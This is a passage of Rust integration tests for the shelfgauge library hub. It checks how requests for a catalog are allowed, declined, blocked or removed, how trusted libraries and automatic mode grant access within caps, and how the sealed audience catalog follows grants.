            at: shelfgauge::annotations::now(),
        };
        let sealed =
            seal_book_request(&keys.seal.0, keys.generation, &binding, &request, ephemeral)
                .unwrap();
        hub.api(
            Method::POST,
            "mailbox",
            Some(&self.token),
            Some(serde_json::json!({
                "library": library.to_string(), "kind": "book_request",
                "id": id, "data": URL_SAFE_NO_PAD.encode(sealed),
            })),
        )
        .await
    }

    /// The `inbox` records of the account, sealed.
    async fn inbox(&self, hub: &TestHub) -> Vec<Vec<u8>> {
        let (_, synced) = hub.api(Method::GET, "sync", Some(&self.token), None).await;
        (synced["records"].as_array().unwrap().iter())
            .filter(|r| r["kind"] == "inbox" && !r["data"].is_null())
            .map(|r| URL_SAFE_NO_PAD.decode(r["data"].as_str().unwrap()).unwrap())
            .collect()
    }
}

/// Requests for the catalog (V3 Phase 50): written while the library is off, decided
/// by its admin, answered in its next round through the reply token: Allow (a grant
/// with a registered read token and a kept reply token), Decline, Block (the next
/// request refused by the hub, until Unblock), Remove access (a message under the
/// grant key, the tokens gone); a closed library takes none, and the reconciliation
/// removes tokens the library holds no grant for.
#[tokio::test]
async fn requests_for_the_catalog_are_decided_and_answered_in_the_librarys_rounds() {
    use shelfgauge::hub_client::access::{self, Decision};
    use shelfgauge_core::access::{
        DECLINED, GRANTED, REMOVED, open_answer, open_message, token_hash,
    };

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let token = lib.hub_library().token.as_str().to_owned();
    let now = shelfgauge::annotations::now;
    let (olga_token, olga_account) = outsider(&hub, "brothers", "olga").await;
    let (ivan_token, ivan_account) = outsider(&hub, "jones", "ivan").await;
    let olga = Asker::new(&olga_token, olga_account, "o1");

    // Closed (the default): the hub refuses.
    let (status, json) = olga.ask(&hub, &library, "Olga").await;
    assert_eq!(
        (status, json["error"].as_str()),
        (StatusCode::FORBIDDEN, Some("closed"))
    );

    // On request, from the settings page; the card goes out in the round.
    let saved = lib
        .post(
            "/settings/hub",
            &[("action", "mode"), ("mode", "on_request")],
        )
        .await;
    assert_eq!(saved.location(), "/settings/hub?done=mode");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (status, json) = olga.ask(&hub, &library, "Olga").await;
    assert_eq!(status, StatusCode::OK, "{json}");

    // The library pulls it and shows it; nothing is answered before a decision.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    // The Dashboard's tab counts it on every page of an admin.
    assert_eq!(tab_count(&lib).await, Some(1));
    let dashboard = lib.get("/dashboard").await.body;
    assert!(
        dashboard
            .contains("1 request for the catalog</span> <a href=\"/dashboard/readers\">Review"),
        "{dashboard}"
    );
    let waiting = access::waiting(&lib.userdata.lock(), now()).unwrap();
    assert_eq!(waiting.len(), 1);
    assert_eq!(
        (
            waiting[0].account,
            waiting[0].address.as_str(),
            waiting[0].name.as_str()
        ),
        (olga_account, "olga.brothers", "Olga")
    );
    assert_eq!(waiting[0].message.as_deref(), Some("From the circle"));
    assert!(olga.inbox(&hub).await.is_empty());

    // The admin's page shows it with the address beside the name (S18).
    let page = lib.get("/dashboard/readers").await;
    assert_eq!(page.status, StatusCode::OK);
    assert!(
        page.body
            .contains("Olga</strong> <span class=\"muted\">&lt;olga.brothers@127.0.0.1:"),
        "{}",
        page.body
    );
    assert!(page.body.contains("From the circle"));

    // Allow, on the page: the grant reaches Olga through her reply token.
    let decided = lib
        .post(
            "/dashboard/readers",
            &[("action", "allow"), ("request", "o1")],
        )
        .await;
    assert_eq!(decided.location(), "/dashboard/readers?done=decided");
    assert_eq!(
        tab_count(&lib).await,
        None,
        "decided, before the next round"
    );
    let page = lib.get("/dashboard/readers").await;
    assert!(page.body.contains("Allowing: waiting for the next sync."));
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let inbox = olga.inbox(&hub).await;
    assert_eq!(inbox.len(), 1);
    let answer = open_answer(&olga.one_time, &olga.binding(&library), &inbox[0]).unwrap();
    assert_eq!(answer.answer, GRANTED);
    let grant = answer.grant.unwrap();
    let grant_key = grant.key().unwrap();
    assert!(
        access::waiting(&lib.userdata.lock(), now())
            .unwrap()
            .is_empty()
    );
    let grants = access::grants(&lib.userdata.lock()).unwrap();
    assert_eq!(
        (
            grants.len(),
            grants[0].state.as_str(),
            grants[0].address.as_str()
        ),
        (1, "granted", "olga.brothers")
    );
    let (_, reads) = hub
        .api(Method::GET, "library/read-tokens", Some(&token), None)
        .await;
    assert_eq!(
        reads["hashes"],
        serde_json::json!([URL_SAFE_NO_PAD.encode(token_hash(&grant.read_token))])
    );
    let (_, given) = hub
        .api(Method::GET, "library/reply-tokens", Some(&token), None)
        .await;
    let expires = given["tokens"][0]["expires_at"].as_i64().unwrap();
    assert!(
        expires > now() + 300 * 86_400,
        "kept for the grant: {given}"
    );

    // Decline: Ivan learns it, and may ask again.
    let ivan = Asker::new(&ivan_token, ivan_account, "i1");
    let (status, _) = ivan.ask(&hub, &library, "Ivan").await;
    assert_eq!(status, StatusCode::OK);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "i1", Decision::Decline).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let inbox = ivan.inbox(&hub).await;
    let answer = open_answer(&ivan.one_time, &ivan.binding(&library), &inbox[0]).unwrap();
    assert_eq!((answer.answer.as_str(), answer.grant), (DECLINED, None));
    let (_, given) = hub
        .api(Method::GET, "library/reply-tokens", Some(&token), None)
        .await;
    assert_eq!(
        given["tokens"].as_array().unwrap().len(),
        1,
        "Ivan's released: {given}"
    );

    assert!(access::waits_for_admin(&lib.userdata.lock(), &ivan_account).unwrap());
    assert!(!access::waits_for_admin(&lib.userdata.lock(), &olga_account).unwrap());

    // Block: answered as declined; the hub refuses Ivan's next request.
    let ivan2 = Asker::new(&ivan_token, ivan_account, "i2");
    let (status, _) = ivan2.ask(&hub, &library, "Ivan").await;
    assert_eq!(status, StatusCode::OK);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "i2", Decision::Block).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let inbox = ivan2.inbox(&hub).await;
    assert_eq!(inbox.len(), 2);
    assert!(inbox.iter().any(|d| {
        open_answer(&ivan2.one_time, &ivan2.binding(&library), d)
            .is_ok_and(|a| a.answer == DECLINED)
    }));
    let ivan3 = Asker::new(&ivan_token, ivan_account, "i3");
    let (status, json) = ivan3.ask(&hub, &library, "Ivan").await;
    assert_eq!(
        (status, json["error"].as_str()),
        (StatusCode::FORBIDDEN, Some("blocked"))
    );
    let blocks = access::blocks(&lib.userdata.lock()).unwrap();
    assert_eq!(
        (blocks.len(), blocks[0].address.as_str()),
        (1, "ivan.jones")
    );
    // Unblocked in the next round.
    assert!(access::unblock(&lib.userdata.lock(), &ivan_account).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let (status, _) = ivan3.ask(&hub, &library, "Ivan").await;
    assert_eq!(status, StatusCode::OK);
    assert!(access::blocks(&lib.userdata.lock()).unwrap().is_empty());
    assert!(
        access::waits_for_admin(&lib.userdata.lock(), &ivan_account).unwrap(),
        "unblocked, but an admin decides"
    );

    // A request answered before, come back under another id, is not answered twice.
    let (_, _) = hub
        .api(
            Method::POST,
            "mailbox/withdraw",
            Some(&ivan_token),
            Some(serde_json::json!({ "library": library.to_string(), "id": "i3" })),
        )
        .await;
    // Ivan's blocked request's one-time key, with a new id and reply token.
    let replayed = Asker {
        one_time: shelfgauge_core::crypto::SealKey::from_seed(*ivan2.one_time.seed()),
        ..Asker::new(&ivan_token, ivan_account, "i4")
    };
    let (status, json) = replayed.ask(&hub, &library, "Ivan").await;
    assert_eq!(status, StatusCode::OK, "{json}");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(
        access::waiting(&lib.userdata.lock(), now())
            .unwrap()
            .is_empty()
    );

    // A stray read token (a library restored from an old copy) goes at the
    // reconciliation that follows any work.
    let stray = URL_SAFE_NO_PAD.encode([7u8; 32]);
    let (status, _) = hub
        .api(
            Method::PUT,
            &format!("library/read-tokens/{stray}"),
            Some(&token),
            None,
        )
        .await;
    assert!(status.is_success());

    // Remove access while the operator pauses mail (V3 Phase 56): the read token goes
    // at once; the message `removed` waits for the end of the pause.
    let now = shelfgauge::annotations::now();
    hub.state
        .hub()
        .set_mail_pause(Some(now + 3600), "a test", now)
        .unwrap();
    assert!(access::remove_access(&lib.userdata.lock(), &olga_account).unwrap());
    shelfgauge::web::hub_sync::round_once(&lib.state).await;
    let (_, reads) = hub
        .api(Method::GET, "library/read-tokens", Some(&token), None)
        .await;
    let olgas = URL_SAFE_NO_PAD.encode(token_hash(&grant.read_token));
    assert!(
        !reads["hashes"].to_string().contains(&olgas),
        "removed at once: {reads}"
    );
    let none = (olga.inbox(&hub).await.iter())
        .filter(|d| {
            open_message(&grant_key, library.as_bytes(), olga_account.as_bytes(), d).is_ok()
        })
        .count();
    assert_eq!(none, 0, "the message waits for the pause");
    assert_eq!(access::grants(&lib.userdata.lock()).unwrap().len(), 1);
    hub.state.hub().set_mail_pause(None, "over", now).unwrap();

    // After it: Olga gets `removed` under the grant key; the tokens go.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let removed = (olga.inbox(&hub).await.iter())
        .filter_map(|d| {
            open_message(&grant_key, library.as_bytes(), olga_account.as_bytes(), d).ok()
        })
        .collect::<Vec<_>>();
    assert_eq!(removed.len(), 1);
    assert_eq!((removed[0].kind.as_str(), removed[0].n), (REMOVED, 1));
    assert!(access::grants(&lib.userdata.lock()).unwrap().is_empty());
    let (_, reads) = hub
        .api(Method::GET, "library/read-tokens", Some(&token), None)
        .await;
    assert_eq!(reads["hashes"], serde_json::json!([]));
    let (_, given) = hub
        .api(Method::GET, "library/reply-tokens", Some(&token), None)
        .await;
    assert_eq!(given["tokens"], serde_json::json!([]));

    // Olga asks again: an admin decides, and Allow ends the memory of the removal.
    assert!(access::waits_for_admin(&lib.userdata.lock(), &olga_account).unwrap());
    let again = Asker::new(&olga_token, olga_account, "o2");
    let (status, json) = again.ask(&hub, &library, "Olga").await;
    assert_eq!(status, StatusCode::OK, "{json}");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "o2", Decision::Allow).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(!access::waits_for_admin(&lib.userdata.lock(), &olga_account).unwrap());
    let grants = access::grants(&lib.userdata.lock()).unwrap();
    assert_eq!(
        (grants[0].origin, grants[0].books),
        (access::Origin::Manual, true)
    );
}

/// Trusted libraries (V3 Phase 56.4): **Trust** beside a request allows it and lets the
/// library's next people in without an admin, at its level; requests seen before, people
/// turned away before and those above the cap wait; changing the level and ending the
/// trust reach the access given when asked to.
#[tokio::test]
async fn people_of_trusted_libraries_are_let_in_without_an_admin() {
    use shelfgauge::hub_client::access::{self, Decision, Level, Origin};
    use shelfgauge::web::hub_sync::round_once;

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let now = shelfgauge::annotations::now;
    let grant = |account: shelfgauge::hub::AccountId| {
        (access::grants(&lib.userdata.lock()).unwrap().into_iter())
            .find(|g| g.account == account)
            .map(|g| (g.origin, g.books, g.state))
    };
    let waits = || access::waiting(&lib.userdata.lock(), now()).unwrap().len();
    let granted = |origin, books| Some((origin, books, "granted".to_owned()));

    // Trust beside Olga's request: allowed, the catalog only.
    let (olga_token, olga) = outsider(&hub, "brothers", "olga").await;
    let ask = async |token: &str, account, id: &str| {
        let (status, json) = Asker::new(token, account, id)
            .ask(&hub, &library, "Ann")
            .await;
        assert_eq!(status, StatusCode::OK, "{json}");
        assert!(round_once(&lib.state).await);
    };
    ask(&olga_token, olga, "o1").await;
    let page = lib.get("/dashboard/readers").await.body;
    assert!(
        page.contains("People of <strong>brothers@127.0.0.1"),
        "{page}"
    );
    let bad = [("action", "trust"), ("request", "o1"), ("level", "all")];
    assert_eq!(
        lib.post("/dashboard/readers", &bad).await.status,
        StatusCode::BAD_REQUEST
    );
    let trust = [("action", "trust"), ("request", "o1"), ("level", "catalog")];
    let saved = lib.post("/dashboard/readers", &trust).await;
    assert_eq!(saved.location(), "/dashboard/readers?done=trusted");
    assert!(round_once(&lib.state).await);
    assert_eq!(grant(olga), granted(Origin::Trusted, false));
    let page = lib.get("/dashboard/readers").await.body;
    assert!(page.contains("1 with access because of it"), "{page}");
    assert!(!page.contains("Trust their library…"), "{page}");

    // Asked again she is let in without an admin, and keeps the books allowed since.
    assert!(
        access::allow_books(&lib.userdata.lock(), &olga)
            .unwrap()
            .is_some()
    );
    ask(&olga_token, olga, "o2").await;
    assert_eq!(waits(), 0);
    assert_eq!(tab_count(&lib).await, None);
    assert_eq!(grant(olga), granted(Origin::Trusted, true));

    // Her access removed, her next request waits though the library is trusted.
    assert!(access::remove_access(&lib.userdata.lock(), &olga).unwrap());
    assert!(round_once(&lib.state).await);
    ask(&olga_token, olga, "o3").await;
    assert_eq!((waits(), grant(olga)), (1, None));
    let page = lib.get("/dashboard/readers").await.body;
    assert!(
        page.contains("It waits for you: their access was removed"),
        "{page}"
    );
    assert!(access::decide(&lib.userdata.lock(), "o3", Decision::Allow).unwrap());
    assert!(round_once(&lib.state).await);
    assert_eq!(grant(olga), granted(Origin::Manual, true));

    // Ivan's request came before his library was trusted: it stays with the admin.
    let (ivan_token, ivan) = outsider(&hub, "jones", "ivan").await;
    ask(&ivan_token, ivan, "i1").await;
    let jones = access::waiting(&lib.userdata.lock(), now()).unwrap()[0].library;
    access::trust(&lib.userdata.lock(), &jones, "jones", Level::Books, now()).unwrap();
    assert!(round_once(&lib.state).await);
    assert_eq!((waits(), grant(ivan)), (1, None));
    let body = serde_json::json!({ "library": library.to_string(), "id": "i1" });
    hub.api(
        Method::POST,
        "mailbox/withdraw",
        Some(&ivan_token),
        Some(body),
    )
    .await;
    // A new one, above the cap of its library: another of its people has access.
    let one = access::Caps {
        trusted: 1,
        others: 200,
    };
    access::set_caps(&lib.userdata.lock(), &one).unwrap();
    (lib.userdata.lock())
        .execute(
            "INSERT INTO hub_grants (account, sender_library, address, name, request_id,
               one_time, grant_key, read_token, reply_token, state, created_at, origin)
             VALUES (?1, ?2, 'eve.jones', 'Eve', 'e1', x'00', x'00', 't', 'u', 'allowing',
               1, 'trusted')",
            [
                shelfgauge::hub::AccountId::new([9; 16]).to_string(),
                jones.to_string(),
            ],
        )
        .unwrap();
    ask(&ivan_token, ivan, "i2").await;
    assert_eq!((waits(), grant(ivan)), (1, None));
    let page = lib.get("/dashboard/readers").await.body;
    assert!(
        page.contains("Their library is trusted, but this request waits"),
        "{page}"
    );
    // Within it, with Eve gone: in, with books.
    let body = serde_json::json!({ "library": library.to_string(), "id": "i2" });
    hub.api(
        Method::POST,
        "mailbox/withdraw",
        Some(&ivan_token),
        Some(body),
    )
    .await;
    (lib.userdata.lock())
        .execute("DELETE FROM hub_grants WHERE request_id = 'e1'", [])
        .unwrap();
    ask(&ivan_token, ivan, "i3").await;
    assert_eq!(grant(ivan), granted(Origin::Trusted, true));

    // The level changed, for Ivan too; then the trust ended with his access.
    let jones = jones.to_string();
    let level = |existing: bool| {
        let mut form = vec![("action", "trust-level"), ("library", jones.as_str())];
        form.push(("level", "catalog"));
        form.extend(existing.then_some(("existing", "on")));
        form
    };
    lib.post("/dashboard/readers", &level(false)).await;
    assert_eq!(grant(ivan), granted(Origin::Trusted, true));
    let saved = lib.post("/dashboard/readers", &level(true)).await;
    assert_eq!(saved.location(), "/dashboard/readers?done=level");
    assert_eq!(grant(ivan), granted(Origin::Trusted, false));
    let end = [
        ("action", "trust-end"),
        ("library", jones.as_str()),
        ("existing", "on"),
    ];
    let saved = lib.post("/dashboard/readers", &end).await;
    assert_eq!(
        saved.location(),
        "/dashboard/readers?done=untrusted-removed"
    );
    assert!(round_once(&lib.state).await);
    assert_eq!(grant(ivan), None);
    assert_eq!(
        lib.post("/dashboard/readers", &end).await.status,
        StatusCode::NOT_FOUND
    );
    let log = lib.get("/dashboard/log").await.body;
    for entry in [
        "trusted another library",
        "changed what a trusted library gets",
        "jones: access removed",
    ] {
        assert!(log.contains(entry), "{entry}: {log}");
    }
}

/// The Automatic mode (V3 Phase 56.4): anyone who asks gets the catalog, never books,
/// without an admin, up to a cap set on Settings → Hub; a request seen before, people
/// turned away before and those above the cap wait; the card still says `on_request`.
#[tokio::test]
async fn the_automatic_mode_gives_the_catalog_to_anyone_who_asks() {
    use shelfgauge::hub_client::access::{self, Caps, Origin};
    use shelfgauge::web::hub_sync::round_once;

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.lending.max_grants = 77;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    let library = lib.hub_library().library_id;
    let now = shelfgauge::annotations::now;
    let mode = async |mode: &str, trusted: &str, others: &str| {
        let form = [
            ("action", "mode"),
            ("mode", mode),
            ("trusted_cap", trusted),
            ("others_cap", others),
        ];
        lib.post("/settings/hub", &form).await
    };
    let caps = || access::caps(&lib.userdata.lock()).unwrap();
    assert_eq!(caps(), Caps::default());
    assert_eq!(
        mode("on_request", "50", "200").await.location(),
        "/settings/hub?done=mode"
    );
    assert!(round_once(&lib.state).await);
    let page = lib.get("/settings/hub").await.body;
    assert!(
        page.contains("name=\"others_cap\" min=\"1\" max=\"200\" value=\"200\""),
        "the hub's 77, but no less than what is set: {page}"
    );
    let ask = async |who: &(String, shelfgauge::hub::AccountId), id: &str| {
        let asker = Asker::new(&who.0, who.1, id);
        let (status, json) = asker.ask(&hub, &library, "Ann").await;
        assert_eq!(status, StatusCode::OK, "{json}");
        assert!(round_once(&lib.state).await);
    };
    let grants = || {
        (access::grants(&lib.userdata.lock()).unwrap().into_iter())
            .map(|g| (g.account, g.origin, g.books))
            .collect::<Vec<_>>()
    };
    let waits = || access::waiting(&lib.userdata.lock(), now()).unwrap().len();

    // Olga asked before: her request stays with the admin.
    let olga = outsider(&hub, "brothers", "olga").await;
    ask(&olga, "o1").await;
    // A number out of range changes nothing.
    let refused = mode("automatic", "50", "0").await;
    assert!(
        refused.body.contains("a number from 1 to"),
        "{}",
        refused.body
    );
    assert!(!access::automatic(&lib.userdata.lock()).unwrap());
    assert_eq!(
        mode("automatic", "5", "1").await.location(),
        "/settings/hub?done=mode"
    );
    assert_eq!(
        caps(),
        Caps {
            trusted: 5,
            others: 1
        }
    );
    assert!(round_once(&lib.state).await);
    assert_eq!((waits(), grants()), (1, vec![]));

    // Ivan asks now: the catalog only, at once.
    let ivan = outsider(&hub, "jones", "ivan").await;
    ask(&ivan, "i1").await;
    assert_eq!(grants(), [(ivan.1, Origin::Automatic, false)]);
    assert_eq!(tab_count(&lib).await, Some(1), "Olga's alone");
    let page = lib.get("/dashboard/readers").await.body;
    assert!(
        page.contains("given automatically · the catalog only"),
        "{page}"
    );
    assert!(page.contains("but this request waits for you"), "{page}");
    let dashboard = lib.get("/dashboard").await.body;
    assert!(dashboard.contains("Gives the catalog to anyone who asks"));
    // The card tells no one.
    let body = serde_json::json!({ "address": "home" });
    let (_, found) = hub
        .api(Method::POST, "lookup", Some(&ivan.0), Some(body))
        .await;
    assert!(!found.to_string().contains("automatic"), "{found}");

    // Eve is above the cap; a trusted library has a cap of its own.
    let eve = outsider(&hub, "others", "eve").await;
    ask(&eve, "e1").await;
    assert_eq!((waits(), grants().len()), (2, 1));
    let kim = outsider(&hub, "cousins", "kim").await;
    let cousins: String = {
        let asker = Asker::new(&kim.0, kim.1, "k1");
        asker.ask(&hub, &library, "Kim").await;
        assert!(round_once(&lib.state).await);
        let conn = lib.userdata.lock();
        let waiting = access::waiting(&conn, now()).unwrap();
        let kims = waiting.iter().find(|r| r.account == kim.1).unwrap();
        access::trust(&conn, &kims.library, "cousins", access::Level::Books, now()).unwrap();
        kims.library.to_string()
    };
    let body = serde_json::json!({ "library": library.to_string(), "id": "k1" });
    hub.api(Method::POST, "mailbox/withdraw", Some(&kim.0), Some(body))
        .await;
    ask(&kim, "k2").await;
    assert!(
        grants().contains(&(kim.1, Origin::Trusted, true)),
        "{cousins}"
    );

    // Removed, Ivan waits when he asks again, with room under the cap.
    assert!(access::remove_access(&lib.userdata.lock(), &ivan.1).unwrap());
    assert!(round_once(&lib.state).await);
    ask(&ivan, "i2").await;
    assert!(!grants().iter().any(|g| g.0 == ivan.1));

    // Back to On request (the numbers not sent stay): a new person waits.
    let back = [("action", "mode"), ("mode", "on_request")];
    lib.post("/settings/hub", &back).await;
    assert_eq!(
        caps(),
        Caps {
            trusted: 5,
            others: 1
        }
    );
    let ann = outsider(&hub, "uncles", "ann").await;
    ask(&ann, "a1").await;
    assert!(!grants().iter().any(|g| g.0 == ann.1));
    let log = lib.get("/dashboard/log").await.body;
    assert!(
        log.contains("opened the catalog to anyone who asks"),
        "{log}"
    );
    assert!(log.contains("stopped giving the catalog to anyone who asks"));
}

/// A library is trusted by its address before anyone of it asked (V3 Phase 56.4): slips
/// are told without asking the hub, the typed address stays in the form, and the first
/// request of its people is answered without an admin.
#[tokio::test]
async fn a_library_is_trusted_by_its_address() {
    use shelfgauge::hub_client::access::{self, Level, Origin};
    use shelfgauge::web::hub_sync::round_once;

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.lookup.unknown_per_day = 1;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(round_once(&lib.state).await);
    let library = lib.hub_library();
    let host = library.hub_url.address_host().to_owned();
    let (token, olga) = outsider(&hub, "brothers", "olga").await;
    let trust = async |address: &str| {
        let form = [
            ("action", "trust-address"),
            ("address", address),
            ("level", "books"),
        ];
        lib.post("/dashboard/readers", &form).await
    };
    let saved = trust(&format!(" @Brothers@{host} ")).await;
    assert_eq!(saved.location(), "/dashboard/readers?done=trusted");
    let trusted = access::trusted(&lib.userdata.lock()).unwrap();
    assert_eq!(
        (trusted.len(), trusted[0].handle.as_str(), trusted[0].level),
        (1, "brothers", Level::Books)
    );
    let asker = Asker::new(&token, olga, "o1");
    let (status, json) = asker.ask(&hub, &library.library_id, "Olga").await;
    assert_eq!(status, StatusCode::OK, "{json}");
    assert!(round_once(&lib.state).await);
    let grants = access::grants(&lib.userdata.lock()).unwrap();
    assert_eq!((grants[0].origin, grants[0].books), (Origin::Trusted, true));
    let log = lib.get("/dashboard/log").await.body;
    assert!(log.contains("brothers: the catalog and books"), "{log}");

    for (address, why) in [
        ("two@@ats", "This is not an address."),
        ("olga.brothers", "This is not a library’s address"),
        ("brothers@other.example.org", "Only libraries on this hub"),
        ("home", "own address"),
        ("nobody", "There is no library at this address."),
        // The day's unknown answers are used up.
        ("brothers", "no more look-ups of this library"),
    ] {
        let page = trust(address).await;
        assert_eq!(page.status, StatusCode::UNPROCESSABLE_ENTITY, "{address}");
        assert!(page.body.contains(why), "{address}: {}", page.body);
        assert!(page.body.contains(&format!("value=\"{address}\"")));
    }

    // A hub of an older shelfgauge has no such call.
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(listener, axum::Router::new()).await });
    (lib.userdata.lock())
        .execute("UPDATE hub_library SET hub_url = ?1", [&url])
        .unwrap();
    let page = trust("cousins").await.body;
    assert!(page.contains("The hub runs an older shelfgauge"), "{page}");
}

/// An Allow above the hub's `max_grants` goes back to the admin, and the round goes on:
/// a removal in it is carried out and makes room.
#[tokio::test]
async fn an_allow_the_hub_has_no_room_for_goes_back_to_the_admin() {
    use shelfgauge::hub_client::access::{self, Decision};
    use shelfgauge::web::hub_sync::round_once;

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.lending.max_grants = 1;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let now = shelfgauge::annotations::now;
    let (token, olga) = outsider(&hub, "brothers", "olga").await;
    Asker::new(&token, olga, "o1")
        .ask(&hub, &library, "Olga")
        .await;
    let (token, ivan) = outsider(&hub, "jones", "ivan").await;
    Asker::new(&token, ivan, "i1")
        .ask(&hub, &library, "Ivan")
        .await;
    assert!(round_once(&lib.state).await);
    let accounts = || {
        (access::grants(&lib.userdata.lock()).unwrap().into_iter())
            .map(|g| g.account)
            .collect::<Vec<_>>()
    };
    access::decide(&lib.userdata.lock(), "o1", Decision::Allow).unwrap();
    assert!(round_once(&lib.state).await);
    assert_eq!(accounts(), [olga]);

    access::decide(&lib.userdata.lock(), "i1", Decision::Allow).unwrap();
    assert!(round_once(&lib.state).await);
    assert_eq!(accounts(), [olga], "no room for Ivan");
    let waiting = access::waiting(&lib.userdata.lock(), now()).unwrap();
    assert_eq!((waiting.len(), waiting[0].decision), (1, None));

    // A removal in the same round makes room first.
    access::decide(&lib.userdata.lock(), "i1", Decision::Allow).unwrap();
    assert!(access::remove_access(&lib.userdata.lock(), &olga).unwrap());
    assert!(round_once(&lib.state).await);
    assert_eq!(accounts(), [ivan]);
}

/// The audience catalog as a person granted access reads it with the read token and
/// the audience key generations they hold: the index's header, the index and the
/// entries by title.
async fn read_audience(
    hub: &TestHub,
    library: &shelfgauge::hub::AccountId,
    read_token: &str,
    keys: &[shelfgauge_core::access::AudienceKey],
) -> (
    shelfgauge_core::catalog::CatalogHeader,
    shelfgauge_core::catalog::Index,
    Vec<shelfgauge_core::catalog::Entry>,
) {
    use shelfgauge::hub_client::catalog::{open, open_catalog_key};
    use shelfgauge::hub_client::keys::AccountKey;
    use shelfgauge_core::catalog::{
        AUDIENCE_SCOPE, CatalogHeader, CatalogPath, Chunk, Index, MAX_CHUNK_LEN, MAX_INDEX_LEN,
        ScopedPath, parse_envelope,
    };
    let (status, blob) = hub.audience_blob(read_token, "index").await;
    assert_eq!(status, StatusCode::OK);
    let header = CatalogHeader::decode(parse_envelope(&blob).unwrap().header).unwrap();
    assert_eq!(header.key_scope, AUDIENCE_SCOPE);
    assert_eq!(header.library, library.to_string());
    let audience = keys
        .iter()
        .find(|k| k.key_id == header.key_id)
        .expect("the generation the index names");
    let key = open_catalog_key(&header, &AccountKey::new(audience.bytes().unwrap())).unwrap();
    let index_path = ScopedPath::audience(CatalogPath::Index);
    let index =
        Index::decode(&open(library, &key, index_path, &blob, MAX_INDEX_LEN).unwrap()).unwrap();
    let mut entries = Vec::new();
    for info in &index.chunks {
        let path = CatalogPath::Chunk(info.number);
        let (status, sealed) = hub.audience_blob(read_token, &path.to_string()).await;
        assert_eq!(status, StatusCode::OK, "{path}");
        let plain = open(
            library,
            &key,
            ScopedPath::audience(path),
            &sealed,
            MAX_CHUNK_LEN,
        )
        .unwrap();
        index.check_chunk(info.number, &plain).unwrap();
        entries.extend(Chunk::decode(&plain).unwrap().entries);
    }
    entries.sort_by(|a, b| a.title.cmp(&b.title));
    (header, index, entries)
}

/// The audience catalog (V3 Phase 51): it appears with the first grant, from the
/// folders shown to other libraries only (separate from the Showcase), sealed under
/// the audience key the grant carries, without publication ids; the members' clean-up
/// leaves it alone; **Change audience key** reaches the person before the catalog is
/// sealed again; it goes with the last grant, and a removed person's reads fail.
#[tokio::test]
async fn the_audience_catalog_follows_the_grants_and_the_audience_key() {
    use shelfgauge::hub_client::{access, audience};
    use shelfgauge_core::access::{AUDIENCE_KEY, open_answer, open_message};

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    let library = lib.hub_library().library_id;
    let token = lib.hub_library().token.as_str().to_owned();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);

    // The Showcase has `sf`; the folder for other libraries is `closed`.
    open_folder(&lib, "sf", true).await;
    // The audience mark is not offered while the library is closed and nobody has
    // access.
    let marks = lib.get("/showcase").await;
    assert!(!marks.body.contains("\"audience\""), "{}", marks.body);
    let saved = lib
        .post(
            "/settings/hub",
            &[("action", "mode"), ("mode", "on_request")],
        )
        .await;
    assert_eq!(saved.location(), "/settings/hub?done=mode");
    let marks = lib.get("/showcase").await;
    assert!(marks.body.contains("\"audience\":[]"), "{}", marks.body);
    let reply = lib
        .post(
            "/showcase",
            &[("path", "closed"), ("open", "1"), ("scope", "audience")],
        )
        .await;
    assert_eq!(reply.status, StatusCode::SEE_OTHER, "{}", reply.body);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    // Nobody has access: no audience catalog on the hub.
    let (_, listed) = hub.api(Method::GET, "catalog", Some(&token), None).await;
    assert!(
        !listed.to_string().contains("\"a/"),
        "no audience blob yet: {listed}"
    );

    // Olga of another library asks and is allowed.
    let (olga_token, olga_account) = outsider(&hub, "brothers", "olga").await;
    let olga = Asker::new(&olga_token, olga_account, "o1");
    let (status, json) = olga.ask(&hub, &library, "Olga").await;
    assert_eq!(status, StatusCode::OK, "{json}");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "o1", access::Decision::Allow).unwrap());
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let inbox = olga.inbox(&hub).await;
